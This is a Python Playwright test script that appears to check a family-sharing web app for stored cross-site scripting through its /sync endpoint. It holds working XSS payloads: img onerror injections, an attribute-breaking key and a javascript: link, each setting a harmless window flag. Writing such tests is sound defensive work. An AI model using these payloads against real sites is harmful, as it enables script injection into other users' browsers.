"""T01. Stored XSS through the shared copy. Anyone holding the family code can POST any key/value to /sync
(the Worker checks only size and type). The client then puts some of those values into innerHTML unescaped.
Each payload sets a window flag when it runs. Also checks that the REAL worker accepts and stores each payload."""
import asyncio, json
from playwright.async_api import async_playwright
from harness import *

T = now_ms()
P = lambda flag: '<img src=x onerror="window.__xss=(window.__xss||[]).concat(\'%s\')">' % flag
CASES = {
  # 1. the item id is the key name after "w:", written into data-claim / data-edititem unescaped (core.js:268-269, 294)
  'w:a"><img src=x onerror="window.__xss=(window.__xss||[]).concat(\'item-id\')">': [{'o': 'Amy', 'n': 'Mittens', 'u': '', 'i': '', 'x': '', 'p': 0, 'a': 'Amy'}, T - 5000],
  # 2. a score value, written raw into the scoreboard (games.js:37 board(); bestOf() returns v.b as is)
  's:triv:Mallory': [{'b': P('score-b'), 'n': 1, 'l': 1}, T - 4000],
  # 3. the snowball count: sbTally() adds v.n with +=, so a string concatenates and is written raw (fun.js:381, 397; games.js:38-39)
  'sb:Mallory|Amy': [{'n': P('snowball-n')}, T - 3000],
  # 4. the scanner percent, written raw into a style attribute and a <b> (fun.js:627)
  's:nn:Mallory': [{'b': '1"></i></i>' + P('nn-b'), 'v': 1, 'r': 0}, T - 2000],
  # 5. a link that is not http(s): href is esc()'d but the scheme is not checked at render time (core.js:267)
  'w:jslink0001': [{'o': 'Amy', 'n': 'Tap Open', 'u': 'javascript:window.__xss=(window.__xss||[]).concat("href-js")', 'i': '', 'x': '', 'p': 0, 'a': 'Amy'}, T - 1000],
}
async def main():
    site = Site(); w = RealWorker()
    try:
        s, j = w.sync(CASES)
        kept = [k for k in CASES if k in j['state']]
        print('real worker.js accepted and stored %d of %d hostile entries (status %d)' % (len(kept), len(CASES), s))
        async with async_playwright() as p:
            b = await p.chromium.launch()
            async with real_phone(b, site, w, who='Nate', extra=LIT) as page:
                await page.wait_for_timeout(800)
                res = {}
                await page.evaluate("LV='Amy'; showTab('lists')"); await page.wait_for_timeout(500)
                res['after Lists tab (Amy’s list)'] = await page.evaluate('window.__xss||[]')
                await page.evaluate("showTab('games')"); await page.wait_for_timeout(500)
                res['after Games tab (scoreboards)'] = await page.evaluate('window.__xss||[]')
                await page.evaluate("openGame('nn')"); await page.wait_for_timeout(600)
                res['after opening the scanner'] = await page.evaluate('window.__xss||[]')
                await page.evaluate("closeLayer(); openGame('sb')"); await page.wait_for_timeout(500)
                res['after opening the snowball sheet'] = await page.evaluate('window.__xss||[]')
                await page.evaluate("closeSheet(); LV='Amy'; showTab('lists')"); await page.wait_for_timeout(400)
                href = await page.evaluate("(function(){var a=[].slice.call(document.querySelectorAll('#lists a.btn')).filter(function(x){return /^javascript:/.test(x.getAttribute('href'))});return a.length?a[0].getAttribute('href').slice(0,40):null})()")
                print('javascript: link rendered as an Open button href:', href)
                # same-tab click (strip target to see whether the scheme itself would run in this origin)
                await page.evaluate("(function(){var a=[].slice.call(document.querySelectorAll('#lists a.btn')).filter(function(x){return /^javascript:/.test(x.getAttribute('href'))})[0]; if(a){a.removeAttribute('target'); a.click();}})()")
                await page.wait_for_timeout(300)
                res['after clicking Open on the javascript: link (same tab)'] = await page.evaluate('window.__xss||[]')
                for k, v in res.items(): print('  %-58s %s' % (k, v))
                print('page errors:', page.errs[:4])
                await page.evaluate("showTab('games'); window.scrollTo(0, 99999)"); await page.wait_for_timeout(300)
                await page.screenshot(path=OUT + '/shots/01-xss-games.png')
            await b.close()
    finally: site.stop(); w.stop()
asyncio.run(main())
